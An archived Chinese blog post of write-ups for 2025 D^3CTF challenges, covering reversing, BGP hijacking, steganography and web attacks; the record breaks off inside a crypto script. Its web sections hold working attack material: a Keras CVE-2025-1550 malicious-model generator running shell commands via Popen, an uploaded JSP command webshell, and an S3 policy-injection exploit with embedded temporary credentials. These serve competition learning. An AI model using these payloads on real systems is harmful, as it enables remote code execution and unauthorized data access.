---
title: 2025 D^3CTF 部分题解
author: S1uM4i
blog_name: S1uM4i
blog_url: https://blog.s1um4i.com/
source_url: https://blog.s1um4i.com/2025-D3CTF
published_at: '2025-06-01'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- Writeup
summary: 咦？有着數喎
license: 版权归原作者所有
content_hash: sha256:15622d8c5a438896d8b79d727ada6ebf03ab5032cae9fc39cc2983572d8a62fe
---

> **原文标题**：2025 D^3CTF 部分题解
> **作者 / 博客**：S1uM4i（[S1uM4i](https://blog.s1um4i.com/)）
> **原文链接**：<https://blog.s1um4i.com/2025-D3CTF>
> **发布日期**：2025-06-01 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

2025-06-01发表[Writeup](/categories/Writeup/)44 分钟读完 (大约6545个字)0次访问

咦？有着數喎

![](./images/01.webp)

# Reverse

## AliceInPuzzle

父子调试进程，子进程创建 puzzle 匿名文件然后塞 payload 进去启动；父进程主要看两个：信号为 SIGTRAP 时检查当前指令是不是 `BRK`，是的话 patch 成`NOP` 并一直解密指令到下一个`BRK`。信号为 SIGSTOP 就把给定的字符串前后颠倒过来。

tracee 的 main 是空的，全局搜 `0xD4200000` 可以找到在 `.init_proc` 的主逻辑，只不过被加密了，写个脚本一路解密下去就完事：

```python
from idc import *
from ida_bytes import *

def patch_code(addr):
    while True:
        before = get_dword(addr)
        after = (before + 0xE3201F) & 0xFFFFFFFF
        patch_dword(addr, after)
        if after == 0xD4200000:
            break
        addr += 4
    print(f"final address: {hex(addr)}")

# 从 BRK 的下一条指令开始，BRK 指令本身 patch 为 NOP
patch_code(0x4020C4)
```

稍微整理下代码，用 python 写完逻辑喂 claude 这个验证逻辑是在干嘛：

> 根据代码分析，这是一个  **数字填充谜题**（类似于数独的变体），具体规则如下：
>
> **谜题规则**
>
> 1. **9x9 网格**：游戏在一个 9×9 的网格上进行
> 2. **连通区域规则** ：每个数字所在的 **连通区域大小必须等于该数字的值**
> 3. **连通性定义**：相同数字的相邻格子（上下左右四个方向）组成连通区域
> 4. **初始约束**：某些位置已经预设了数字，不能修改

本来想找个正经算法求解下，结果队友用瞪眼法直接秒了，嘻嘻

![](./images/02.webp)

```python
game_mat = [
    3, 6, 6, 6, 6, 6, 6, 2, 2,
    3, 3, 2, 2, 4, 4, 3, 3, 1,
    6, 6, 6, 6, 5, 4, 4, 3, 6,
    6, 2, 2, 6, 5, 6, 6, 6, 6,
    4, 7, 7, 7, 5, 5, 5, 8, 6,
    4, 4, 4, 7, 7, 6, 3, 8, 8,
    5, 6, 6, 6, 7, 6, 3, 3, 8,
    5, 6, 6, 6, 7, 6, 6, 8, 8,
    5, 5, 5, 2, 2, 6, 6, 8, 8
]

m = get_input_bytes(game_mat)
m = bytes(m).hex()
m = m[::-1]

import hashlib
print(hashlib.md5(m.encode()).hexdigest())
```

## d3rpg-revenge

一眼 rpgmaker 做的 rpg，不过从来没逆过，瞎 jb 逆了。`d3rpg.exe`就是个启动程序，`d3rpg.dll`是主体，`RGSSGameMain`会引用 `d3rpg.d3ssad`，可能是什么加密数据包，给文件名下硬断跟到`0x1000A7E0` 可以找到解密相关代码。依样画葫芦写个脚本解密：

```python
ssad = open('d3rpg.d3ssad', 'rb').read()[8:]

def get_dword(data, offset):
    return int.from_bytes(data[offset:offset + 4], 'little')

def decrypt_data(data: bytes, subkey: int) -> bytes:
    res = b''
    for i in range(0, len(data), 4):
        dword = get_dword(data, i)
        decrypted_dword = dword ^ subkey
        subkey = (9 * subkey + 114) & 0xffffffff
        res += decrypted_dword.to_bytes(4, 'little')
    return res

idx = 0
key = 0xCBAAFBEE

# 格式：4 字节文件名长度 | 文件名 | 4 字节数据长度 | 数据
# 都需要解密，解密后的数据放在./assets/ 目录下，必要时需要创建文件夹
while idx < len(ssad):
    name_len = get_dword(ssad, idx)
    name_len ^= key
    key = (9 * key + 114) & 0xffffffff
    idx += 4

    name = bytearray(ssad[idx:idx + name_len])
    for i in range(name_len):
        name[i] ^= key & 0xff
        key = (9 * key + 114) & 0xffffffff
    name = name.decode('utf-8')
    idx += name_len

    data_len = get_dword(ssad, idx)
    data_len ^= key
    key = (9 * key + 114) & 0xffffffff
    idx += 4

    data = ssad[idx:idx + data_len]
    decrypted_data = decrypt_data(data, key)
    idx += data_len

    # 改用 os 路径，在文件夹不存在的时候会创建文件夹
    import os
    os.makedirs(os.path.dirname(f'./assets/{name}'), exist_ok=True)
    with open(f'./assets/{name}', 'wb') as f:
        f.write(decrypted_data)
```

这样就把数据解包了，但有很多 rxdata 文件不知道是干啥的，搜了一下说是 ruby 的序列化文件什么的，找个开源项目解析下：https://github.com/GamingLiamStudios/rxdataToJSON

`Map002.rxdata`就有相关的 flag 检测逻辑，输入 flag 后会触发 `check` 函数进行检查，问题就是这个 `check` 函数是在哪。

问 claude 说是有个 `Scripts.rxdata` 会有相应逻辑，但解包出来的文件没这个名字，结果把文件 `Unknown` 改成 `Scripts.rxdata` 再喂 rxdataToJSON 就行了，不知道是不是故意的😅

接下来就是简单 ruby 源码阅读了，实际检查就一点反调试 +xxtea，直接解密就行：

```c
#include <stdio.h>
#include <stdint.h>
#define DELTA 0xf1919810
#define MX (((z>>5^y<<2) + (y>>3^z<<4)) ^ ((sum^y) + (key[(p&3)^e] ^ z)))

void btea(uint32_t *v, int n, uint32_t const key[4])
{
    uint32_t y, z, sum;
    unsigned p, rounds, e;
    if (n > 1)            /* Coding Part */
    {
        rounds = 6 + 52/n;
        sum = 0;
        z = v[n-1];
        do
        {
            sum += DELTA;
            e = (sum >> 2) & 3;
            for (p=0; p<n-1; p++)
            {
                y = v[p+1];
                z = v[p] += MX;
            }
            y = v[0];
            z = v[n-1] += MX;
        }
        while (--rounds);
    }
    else if (n < -1)      /* Decoding Part */
    {
        n = -n;
        rounds = 6 + 52/n;
        sum = rounds*DELTA;
        y = v[0];
        do
        {
            e = (sum >> 2) & 3;
            for (p=n-1; p>0; p--)
            {
                z = v[p-1];
                y = v[p] -= MX;
            }
            z = v[n-1];
            y = v[0] -= MX;
            sum -= DELTA;
        }
        while (--rounds);
    }
}

int main()
{
    char enc[] = {46, 21, 111, 125, 234, 114, 192, 82, 44, 29, 191, 6, 242, 67, 93, 187, 143, 73, 222, 77, 0};
    char key[] = "rpgmakerxp_D3CTF";

    uint32_t *v = (uint32_t *)enc;
    btea(v, -5, (uint32_t *)key);
    for (int i = 0; i < 20; i++) {
        printf("%c", enc[i]);
    }
}
```

---

# Misc

## d3RPKI

`t2-3` **实际上并没有通过**
**BGP** **宣告它自己所在的**
**`10.4.0.0/24`**
**网段**。因此，

t2-1 使用手法显得消息是 t2-3 发的，宣告 10.4.0.5 收 flag。

```
protocol bgp t1_modified_export from BGP_peers {
    local 10.0.0.2 as 4211110002;
    neighbor 10.0.0.1 as 4211110001; # This is t1
    ipv4 {
        export filter {
            if net = 10.4.0.5/32 then {
                        bgp_path.empty;
                        bgp_path.prepend(4211110004); # Path becomes (4211110004)
                accept;
            }
            if source ~ [RTS_STATIC, RTS_BGP] then accept;
            reject;
        };
    };
}
```

---

## d3image

solve.py

```python
import torch
from model import Model
from utils import DWT, IWT, bits_to_bytearray, bytearray_to_text
import torchvision
from collections import Counter
from PIL import Image
import torchvision.transforms as T

# 图像预处理变换
transform_test = T.Compose(
    [
        T.CenterCrop((720, 1280)),
        T.ToTensor(),
    ]
)

class INV_block_inverse:
    """INV_block 的逆向操作实现 """

    def __init__(self, inv_block, clamp=2.0):
        self.inv_block = inv_block
        self.channels = 3
        self.clamp = clamp

    def e(self, s):
        return torch.exp(self.clamp * 2 * (torch.sigmoid(s) - 0.5))

    def inverse(self, y):
        """INV_block 的逆向操作 """
        y1, y2 = (
            y.narrow(1, 0, self.channels * 4),
            y.narrow(1, self.channels * 4, self.channels * 4),
        )

        # 逆向计算 y1 -> x1, y2 -> x2
        # 原始: y1 = x1 + f(x2), y2 = e(s1) * x2 + t1
        # 逆向: x1 = y1 - f(x2), x2 = (y2 - t1) / e(s1)

        # 首先需要从 y1 计算 s1 和 t1
        s1, t1 = self.inv_block.r(y1), self.inv_block.y(y1)

        # 计算 x2
        x2 = (y2 - t1) / self.e(s1)

        # 计算 x1
        t2 = self.inv_block.f(x2)
        x1 = y1 - t2

        return torch.cat((x1, x2), 1)

def load_model(model_path):
    """ 加载预训练模型 """
    state_dicts = torch.load(model_path, map_location=device)
    network_state_dict = {
        k: v for k, v in state_dicts["net"].items() if "tmp_var" not in k
    }
    d3net.load_state_dict(network_state_dict)
    print(" 模型加载成功！")

def transform2tensor(img_path):
    """ 将图像转换为张量 """
    img = Image.open(img_path)
    img = img.convert("RGB")
    return transform_test(img).unsqueeze(0).to(device)

def decode_with_inverse_network(steg_img_path, cover_img_path):
    """ 使用逆向网络进行解码 """
    print(f" 正在使用逆向网络解码图像: {steg_img_path}")

    # 加载图像
    steg_tensor = transform2tensor(steg_img_path)
    cover_tensor = transform2tensor(cover_img_path)
    B, C, H, W = steg_tensor.size()

    # 小波变换
    steg_dwt = dwt(steg_tensor)
    cover_dwt = dwt(cover_tensor)

    # 创建逆向网络实例
    inv_blocks = [
        INV_block_inverse(d3net.model.inv1),
        INV_block_inverse(d3net.model.inv2),
        INV_block_inverse(d3net.model.inv3),
        INV_block_inverse(d3net.model.inv4),
        INV_block_inverse(d3net.model.inv5),
        INV_block_inverse(d3net.model.inv6),
        INV_block_inverse(d3net.model.inv7),
        INV_block_inverse(d3net.model.inv8),
    ]

    with torch.no_grad():
        # 构造网络输出（我们有隐写图像，需要找到原始载荷）
        # 假设网络输出是 [steg_dwt, unknown_payload_dwt]
        # 我们需要逆向推导出输入 [cover_dwt, original_payload_dwt]

        # 尝试不同的载荷重构
        zero_payload_dwt = dwt(torch.zeros(B, C, H, W).to(device))

        # 构造假设的网络输出
        assumed_output = torch.cat([steg_dwt, zero_payload_dwt], dim=1)

        # 通过逆向网络链进行反向传播
        current = assumed_output
        for inv_block in reversed(inv_blocks):
            try:
                current = inv_block.inverse(current)
                print(f" 逆向块处理完成，当前张量形状: {current.shape}")
            except Exception as e:
                print(f" 逆向处理出现错误: {e}")
                break

        # 提取重构的载荷
        if current.shape[1] >= 24:
            reconstructed_cover_dwt = current.narrow(1, 0, 12)
            reconstructed_payload_dwt = current.narrow(1, 12, 12)

            # 转换回空间域
            reconstructed_payload = iwt(reconstructed_payload_dwt)

            # 验证重构的载体图像是否接近原始载体图像
            reconstructed_cover = iwt(reconstructed_cover_dwt)
            cover_diff = torch.mean(torch.abs(reconstructed_cover - cover_tensor))
            print(f" 重构载体图像与原始载体图像的差异: {cover_diff.item()}")

            # 提取二进制位
            secret_bits = reconstructed_payload.view(-1) > 0
            bits = secret_bits.data.int().cpu().numpy().tolist()

            print(f" 从重构载荷中提取到 {len(bits)} 个二进制位 ")

            # 尝试解码
            candidates = Counter()
            try:
                byte_data = bits_to_bytearray(bits)
                for candidate in byte_data.split(b"\x00\x00\x00\x00"):
                    if len(candidate) > 0:
                        decoded_text = bytearray_to_text(bytearray(candidate))
                        if decoded_text and (
                            "d3ctf{" in decoded_text or "flag" in decoded_text.lower()
                        ):
                            candidates[decoded_text] += 1
                            print(f" 找到候选 flag: {decoded_text}")
            except Exception as e:
                print(f" 解码过程中出现错误: {e}")

            if len(candidates) > 0:
                best_candidate, count = candidates.most_common(1)[0]
                return best_candidate

    return None

def simple_difference_analysis(steg_img_path, cover_img_path):
    """ 简单的差异分析方法 """
    print(" 尝试简单差异分析...")

    steg_tensor = transform2tensor(steg_img_path)
    cover_tensor = transform2tensor(cover_img_path)

    # 直接计算像素差异
    diff = steg_tensor - cover_tensor

    # 尝试将差异转换为二进制信息
    # 方法 1: 基于差异的符号
    diff_binary = (diff > 0).float()
    bits1 = diff_binary.view(-1).data.int().cpu().numpy().tolist()
    result1 = try_decode_bits(bits1, " 差异符号法 ")

    # 方法 2: 基于差异的阈值
    threshold = torch.std(diff) * 0.5
    diff_binary2 = (torch.abs(diff) > threshold).float()
    bits2 = diff_binary2.view(-1).data.int().cpu().numpy().tolist()
    result2 = try_decode_bits(bits2, " 差异阈值法 ")

    return result1 or result2

def try_decode_bits(bits, method_name):
    """ 尝试从二进制位解码文本 """
    print(f"{method_name}: 提取到 {len(bits)} 个二进制位 ")

    candidates = Counter()

    try:
        # 尝试不同的起始位置，因为信息可能不是从第 0 位开始的
        for start_offset in range(0, min(1000, len(bits)), 8):
            trimmed_bits = bits[start_offset:]
            if len(trimmed_bits) < 64:  # 至少需要 8 个字节
                continue

            byte_data = bits_to_bytearray(trimmed_bits)
            for candidate in byte_data.split(b"\x00\x00\x00\x00"):
                if len(candidate) > 10:  # 至少 10 字节才可能是有效的 flag
                    decoded_text = bytearray_to_text(bytearray(candidate))
                    if decoded_text and (
                        "d3ctf{" in decoded_text or "flag" in decoded_text.lower()
                    ):
                        candidates[decoded_text] += 1
                        print(f"{method_name}: 找到候选 flag: {decoded_text}")
    except Exception as e:
        print(f"{method_name}: 解码过程中出现错误: {e}")
        return None

    if len(candidates) > 0:
        best_candidate, count = candidates.most_common(1)[0]
        print(f"{method_name}: 解码成功！")
        return best_candidate
    else:
        print(f"{method_name}: 未找到有效的隐藏信息 ")
        return None

if __name__ == "__main__":
    # 设置设备
    device = torch.device("cuda:0" if torch.cuda.is_available() else "cpu")
    print(f" 使用设备: {device}")

    # 初始化模型和小波变换
    d3net = Model(cuda=torch.cuda.is_available())
    d3net.eval()

    dwt = DWT()
    iwt = IWT()

    # 加载预训练模型
    load_model("magic.potions")

    # 解码图像
    steg_image = "mysterious_invitation.png"
    cover_image = "poster.png"

    print(" 方法 1: 尝试逆向网络解码...")
    flag = decode_with_inverse_network(steg_image, cover_image)

    if not flag:
        print("\n 方法 2: 尝试简单差异分析...")
        flag = simple_difference_analysis(steg_image, cover_image)

    if flag:
        print(f"\n🎉 CTF Flag 找到了！")
        print(f"Flag: {flag}")
    else:
        print("\n❌ 所有解码方法都失败了 ")
```

---

## d3rpg-signin

Part0:
地下室找到村长，购买调试功能后回到地表，找到地图右下角的水井，检查内存即可找到密码。输入后得到 flag0.

![](./images/03.webp)

![](./images/04.webp)

part1：

![](./images/05.webp)

part2：地下室再爬个洞找到商人，-255rmb 会变成 +1rmb，但是第二件商品需要 128rmb

![](./images/06.webp)

part3：地板上的摩斯密码

![](./images/07.webp)

![](./images/08.webp)

![](./images/09.webp)

---

# Web

## tidy quic

~~不难发现~~，当存在 ContentLength 的时候，就会从 BufferPool
里面拿一个对应长度的 buffer 出来用。并且读取 body
内容的时候，没有清空原有 buffer，也没有验证读取内容是否达到
ContentLength 个 bytes。这就导致如果 ContentLength 比 body 长，buffer
后面的 bytes 就会有之前 POST 的内容，拼接后的内容不会被 WAF 检测。

于是先提交 `I want __ag` 再提交
`I want fl`（两者的 Content-Length 都设置成 11），后面那个
POST 就 (大概率) 会拼成 `I want flag`。

```python
# 改编自 https://github.com/aiortc/aioquic/blob/main/examples/http3_client.py
configuration = QuicConfiguration(is_client=True, alpn_protocols=H3_ALPN, verify_mode=ssl.CERT_NONE)
async with connect('127.0.0.1', '8080', configuration=configuration, create_protocol=HttpClient) as client:
    await client.post('https://127.0.0.1:8080/', data=b'I want __ag', headers={'content-length': '11'})
    events = await client.post('https://127.0.0.1:8080/', data=b'I want fl', headers={'content-length': '11'})
    for event in events:
        if isinstance(event, DataReceived):
            print(f"Data received: {event.data}")
```

---

## d3model

1. Keras < 3.9 RCE 漏洞： CVE-2025-1550
2. Exp :
   https://blog.huntr.com/inside-cve-2025-1550-remote-code-execution-via-keras-models
3. 容器不出网
4. index.html 可写
5. 用下面的 exp.py 生成 model.keras，上传，即可看到 flag

Exp:

1. exp.py

```python
import zipfile
import json
from keras.models import Sequential
from keras.layers import Dense
import numpy as np
import os

model_name="model.keras"

x_train = np.random.rand(100, 28*28)
y_train = np.random.rand(100)

model = Sequential([Dense(1, activation='linear', input_dim=28*28)])

model.compile(optimizer='adam', loss='mse')
model.fit(x_train, y_train, epochs=5)
model.save(model_name)

with zipfile.ZipFile(model_name,"r") as f:
    config=json.loads(f.read("config.json").decode())

config["config"]["layers"][0]["module"]="keras.models"
config["config"]["layers"][0]["class_name"]="Model"
config["config"]["layers"][0]["config"]={
    "name":"mvlttt",
    "layers":[
        {
            "name":"mvlttt",
            "class_name":"function",
            "config":"Popen",
            "module": "subprocess",
            "inbound_nodes":[{"args":[["echo $(env) >> index.html"]],"kwargs":{"bufsize":-1,"shell": True}}]
        }],
            "input_layers":[["mvlttt", 0, 0]],
            "output_layers":[["mvlttt", 0, 0]]
        }

with zipfile.ZipFile(model_name, 'r') as zip_read:
    with zipfile.ZipFile(f"tmp.{model_name}", 'w') as zip_write:
        for item in zip_read.infolist():
            if item.filename != "config.json":
                zip_write.writestr(item, zip_read.read(item.filename))

os.remove(model_name)
os.rename(f"tmp.{model_name}",model_name)

with zipfile.ZipFile(model_name,"a") as zf:
        zf.writestr("config.json",json.dumps(config))

print("[+] Malicious model ready")
```

2. config.json

```bash
{
  "config": {
    "layers": [
      {
        "module": "keras.models",
        "class_name": "Model",
        "config": {
          "layers": [
            {
              "module": "keras.models",
              "class_name": "Model",
              "config": {
                "name": "mvlttt",
                "layers": [
                  {
                    "name": "mvlttt",
                    "class_name": "function",
                    "config": "Popen",
                    "module": "subprocess",
                    "inbound_nodes": [
                      {
                        "args": [[ "echo $(env) >> index.html" ] ],
                        "kwargs": {
                          "bufsize": -1,
                          "shell": true
                        }
                      }
                    ]
                  }
                ],
                "input_layers": [[ "mvlttt", 0, 0 ] ],
                "output_layers": [[ "mvlttt", 0, 0 ] ]
              }
            }
          ]
        }
      }
    ]
  }
}
```

---

## d3jtar

jadx 反编译静态分析源码发现上传文件过滤了各种后缀，比如第一个 jsp，并且过滤了

一开始直接丢给 AI 分析了一轮，构建出整体框架，发现只有三个路由：`view`，`Backup`，`Upload`

进行 backup 操作的时候发现会将 views 下的文件保存为 backup.tar 归档，然后在 restore 时解压出来，一开始想到构造一个带有可造成路径穿越的文件的 backup.tar，restore 出来路径穿越覆盖掉一开始的 backup.tar，然后再 restore 一次来将 jsp 马写入 views，试了，无果，untar 的时候不会递归解压，反编译的代码也显示了这一点。但是发现 untar 的过程没有进行检查，可以猜测大概是要 backup 然后 restore

POST 上传 jsp 马

```python
POST /Upload HTTP/1.1
Host: 35.241.98.126:31160
Content-Length: 710
Accept-Language: zh-CN,zh;q=0.9
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Safari/537.36
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryn4OruM32HnKlqw5n
Accept: */*
Origin: http://35.241.98.126:31454
Referer: http://35.241.98.126:31454/
Accept-Encoding: gzip, deflate, br
Connection: keep-alive

------WebKitFormBoundaryn4OruM32HnKlqw5n
Content-Disposition: form-data; name="file"; filename="testn.jųp"
Content-Type: application/octet-stream

<%@ page import="java.util.*, java.io.*" %>
<%
if (request.getParameter("cmd") != null) {
    Process p = Runtime.getRuntime().exec(request.getParameter("cmd"));
    BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream()));
    String line;
    while ((line = br.readLine()) != null) {
        out.println(line + "<br>");
    }
}
%>
<h1>Webshell Active</h1>
<form method="GET">
    <input type="text" name="cmd" size="80">
    <input type="submit" value="Execute">
</form>
------WebKitFormBoundaryn4OruM32HnKlqw5n--
```

![](./images/10.webp)

执行命令 Get Flag

![](./images/11.webp)

![](./images/12.webp)

分析源码

![](./images/13.webp)

这个 `getNameBytes`
函数存在一个严重的字符编码处理漏洞，根本原因是 Unicode
字符被直接截断为低 8 位字节

```java
public static int getNameBytes(StringBuffer name, byte[] buf, int offset, int length){
    int i;
    for (i=0; i<length && b  i<name.length(); ++i){
        buf[offset+i] = (byte) name.charAt(i); // 漏洞点
    }
    for(; i < length; ++i){
        buf[offset+i] = 0;
    }
}
```

字符转换过程：

- `name.charAt(i)` 返回 16 位 Unicode
  字符（0-65535）
- `(byte)` 强制转换为 8 位字节（-128 到 127）
- 高 8 位数据被丢弃，只保留低 8 位

---

## d3invitation

题目容器显示有一个 minio，一开始先测试了 minio 的未授权信息泄露 CVE，无果，遂继续抓包分析，并将 `static/js/tools.js` 丢给 AI 分析了一下，发现总共就三个接口：`/api/genSTSCreds`，`/api/getObject`，`/api/putObject`

/api/genSTSCreds 接口获取 STS 凭证

```yaml
POST /api/genSTSCreds HTTP/1.1
Host: 34.150.83.54:31668
Content-Length: 26
Accept-Language: zh-CN,zh;q=0.9
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Safari/537.36
Content-Type: application/json
Accept: */*
Origin: http://34.150.83.54:31668
Referer: http://34.150.83.54:31668/
Accept-Encoding: gzip, deflate, br
Connection: keep-alive

{"object_name":"test.txt"}
```

测试发现返回的 STS 凭证只能用来读取对应名称的对象，显然有策略控制只能访问对应名称的存储桶对象

用 web 服务提供的读取存储桶接口要注意将 secret_access_key 进行 URL 编码 (对`+` 号进行 URL 编码)

尝试过爆破 JWT SECRET，无果

然后将返回的 STS 凭证的 session_token 的内容拿去 jwt 解密，发现 `sessionPolicy` 部分有输入的内容（object_name）存在，猜测可以进行 RAM 策略注入

https://forum.butian.net/share/4340

先测试了一下通过注入来扩展策略的资源 (Resources) 范围

```
{"object_name":"*\",\"arn:aws:s3:::*"}
```

发现可以访问当前存储桶上传的所有文件，确实是可以注入的

构造注入允许执行所有 Action 的策略

```yaml
POST /api/genSTSCreds HTTP/1.1
Host: 127.0.0.1:11243
Content-Length: 99
sec-ch-ua-platform: "Windows"
Accept-Language: zh-CN,zh;q=0.9
sec-ch-ua: "Not.A/Brand";v="99", "Chromium";v="136"
Content-Type: application/json
sec-ch-ua-mobile: ?0
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Safari/537.36
Accept: */*
Origin: http://127.0.0.1:11243
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: http://127.0.0.1:11243/
Accept-Encoding: gzip, deflate, br
Connection: keep-alive

{"object_name": "*\"]},{\"Effect\":\"Allow\",\"Action\":[\"s3:*\"],\"Resource\":[\"arn:aws:s3:::*"}
```

一开始请求的时候报错`SignatureDoesNotMatch`

```xml
<?xml version="1.0" encoding="UTF-8"?>
<Error><Code>SignatureDoesNotMatch</Code><Message>The request signature we calculated does not match the signature you provided. Check your key and signing method.</Message><Resource>/</Resource><RequestId>18445CC363C4457D</RequestId><HostId>dd9025bab4ad464b049177c95eb6ebf374d3b3fd1af9251148b658df7ac2e3e8</HostId></Error>
```

后面发现错误原因是缺少安全令牌的签名计算，我将
`x-amz-security-token`
加入了请求头，但没有包含在签名计算中，MinIO 会验证所有签名头部的完整性

![](./images/14.webp)

访问根目录，可以看到 flag 存储桶，访问里面的 flag 键得到 flag

![](./images/15.webp)

DeepSeek 一把梭 Exp：

```python
import hmac
import hashlib
import datetime
import urllib.parse
import requests

# 更改为自己通过 /api/genSTSCreds 获取的
ACCESS_KEY = "PTKZVLPN95ORZHJTBK0D"
SECRET_KEY = "d9QeMbVCgiMUE+EJ1eHfZIZlll+f6qmoL42HQTif"
SESSION_TOKEN = "eyJhbGciOiJIUzUxMiIsInR5cCI6IkpXVCJ9.eyJhY2Nlc3NLZXkiOiJQVEtaVkxQTjk1T1JaSEpUQkswRCIsImV4cCI6MTc0ODYyODI3MSwicGFyZW50IjoiQjlNMzIwUVhIRDM4V1VSMk1JWTMiLCJzZXNzaW9uUG9saWN5IjoiZXlKV1pYSnphVzl1SWpvaU1qQXhNaTB4TUMweE55SXNJbE4wWVhSbGJXVnVkQ0k2VzNzaVJXWm1aV04wSWpvaVFXeHNiM2NpTENKQlkzUnBiMjRpT2xzaWN6TTZSMlYwVDJKcVpXTjBJaXdpY3pNNlVIVjBUMkpxWldOMElsMHNJbEpsYzI5MWNtTmxJanBiSW1GeWJqcGhkM002Y3pNNk9qcGtNMmx1ZG1sMFlYUnBiMjR2SWwxOUxIc2lSV1ptWldOMElqb2lRV3hzYjNjaUxDSkJZM1JwYjI0aU9sc2ljek02S2lKZExDSlNaWE52ZFhKalpTSTZXeUpoY200NllYZHpPbk16T2pvNktpSmRmVjE5In0.wgYw9JJXuiACRXaZmIh2i-GSVUSEUW1kNLkRenMPpntr4r9DasxvArw0llt1eROVuTiOFR9Z3SSI0xpDzDDlwQ"
MINIO_ENDPOINT = "http://34.150.83.54:30761"

def sign(key, msg):
    return hmac.new(key, msg.encode('utf-8'), hashlib.sha256).digest()

def get_signature_key(key, date_stamp, region_name, service_name):
    k_date = sign(('AWS4' + key).encode('utf-8'), date_stamp)
    k_region = sign(k_date, region_name)
    k_service = sign(k_region, service_name)
    return sign(k_service, 'aws4_request')

def generate_aws_headers(method, path):
    # 获取时间和主机信息
    now = datetime.datetime.utcnow()
    amz_date = now.strftime('%Y%m%dT%H%M%SZ')
    date_stamp = now.strftime('%Y%m%d')
    host = MINIO_ENDPOINT.split('//')[1].split('/')[0]  # 正确获取主机: 端口

    # 规范 URI 编码 (关键修复)
    canonical_uri = '/' + '/'.join(
        urllib.parse.quote(segment, safe='')
        for segment in path.split('/')
    )

    # 规范查询字符串 (本例中为空)
    canonical_querystring = ""

    # 规范头部 (按字母顺序排序)
    canonical_headers = f"host:{host}\n"
    canonical_headers += f"x-amz-date:{amz_date}\n"
    canonical_headers += f"x-amz-security-token:{SESSION_TOKEN}\n"  # 包含在签名中

    signed_headers = "host;x-amz-date;x-amz-security-token"  # 按字母顺序

    # 规范请求体哈希 (GET 请求为空)
    payload_hash = hashlib.sha256(b'').hexdigest()

    # 构建规范请求
    canonical_request = (
        f"{method}\n"
        f"{canonical_uri}\n"
        f"{canonical_querystring}\n"
        f"{canonical_headers}\n"
        f"{signed_headers}\n"
        f"{payload_hash}"
    )

    # 创建待签名字符串
    algorithm = "AWS4-HMAC-SHA256"
    credential_scope = f"{date_stamp}/us-east-1/s3/aws4_request"
    string_to_sign = (
        f"{algorithm}\n"
        f"{amz_date}\n"
        f"{credential_scope}\n"
        f"{hashlib.sha256(canonical_request.encode('utf-8')).hexdigest()}"
    )

    # 计算签名
    signing_key = get_signature_key(SECRET_KEY, date_stamp, "us-east-1", "s3")
    signature = hmac.new(
        signing_key,
        string_to_sign.encode('utf-8'),
        hashlib.sha256
    ).hexdigest()

    # 构建授权头
    authorization_header = (
        f"{algorithm} Credential={ACCESS_KEY}/{credential_scope}, "
        f"SignedHeaders={signed_headers}, "
        f"Signature={signature}"
    )

    return {
        'Host': host,
        'x-amz-date': amz_date,
        'x-amz-security-token': SESSION_TOKEN,
        'Authorization': authorization_header
    }

def list_all_buckets():
    headers = generate_aws_headers("GET", f"/")
    url = f"{MINIO_ENDPOINT}/"
    response = requests.get(url, headers=headers)

    if response.status_code == 200:
        print("[+] 所有存储桶列表:")
        print(response.text)
        return response.text
    else:
        print("[ERROR]")
        print(response.text)

# 使用示例
if __name__ == "__main__":
    headers = generate_aws_headers("GET", "flag/flag")
    # 发送请求
    response = requests.get(
        f"{MINIO_ENDPOINT}/flag/flag",
        headers=headers
    )
    print(response.text)
```

---

# Crypto

## d3guess

```python
import os
os.environ['TERM'] = 'xterm'

from pwn import *
from tqdm import trange

context.proxy = (socks.HTTP, '172.27.224.1', 7897)

class Gao:
    def __init__(self):
        self.conn = process(['python3', 'another.py'])
        # self.conn = remote('35.220.136.70', '30591')
        self.rng_counter = 0
        self.randoms = []
        self.positions = []
        self.dest = 624 * 32
        self.bit_counter = 0

        self.fail_counter = 0

    def gao_1_one(self):
        current_randoms = []
        current_positions = []
        random_position = self.rng_counter
        self.rng_counter += 1

        self.conn.recvuntil('give me a number > ')
        self.conn.sendline('0')
        k = 6 - int(float(self.conn.recvline().decode().strip()) / 0.075)
        self.rng_counter += 2
        l = 2**31 * k // 3
        r = (2**31 * (k+1) + 2) // 3
        while (r - l > 1):
            mid = (l + r) // 2
            t = mid + 2**31 - 1
            self.conn.recvuntil('give me a number > ')
            self.conn.sendline(str(t))
            feedback = self.conn.recvline().decode().strip()
            self.rng_counter += 2
            if feedback == '0.225':
                r = mid
            elif feedback == '0.3':
                l = mid
            else:
                print("Unexpected feedback:", feedback)
                raise Exception
        self.conn.recvuntil('give me a number > ')
        self.conn.sendline(str(l))
        current_randoms = [f'{l - 1:032b}'] + current_randoms
        current_positions = [random_position] + current_positions
        self.randoms.extend(current_randoms)
        self.positions.extend(current_positions)
        self.bit_counter += 32

    def gao_1(self):
        for i in trange(350):
            self.gao_1_one()

    def find_mid(self, interval_prob: list[tuple[int, int, float]]) -> int:
        def calc_weighted_sum(interval_prob: list[tuple[int, int, float]], mid: int):
            weighted_sum = 0
            for l, r, prob in interval_prob:
                if mid < l:
                    break
                elif mid > r:
                    weighted_sum += (r - l + 1) * prob
                else:
                    weighted_sum += (mid - l + 1) * prob
            return weighted_sum
        all_prob = 0
        for l, r, prob in interval_prob:
            all_prob += (r - l + 1) * prob
        half_prob = all_prob / 2
        L = 1
        R = 2**32 - 1
        while (R - L > 1):
            MID = (L + R) // 2
            # Calculate weighted sum till mid
            weighted_sum = calc_weighted_sum(interval_prob, MID)
            if weighted_sum < half_prob:
                L = MID
            else:
                R = MID

        return L

    def gao_2_one(self):
        random_position = self.rng_counter
        current_guess = []
        current_result = []
        self.rng_counter += 1
        x_l = 1
        x_r = 2**31 - 1

        def extend_randoms(is_win: bool):
            current_randoms = []
            current_positions = []

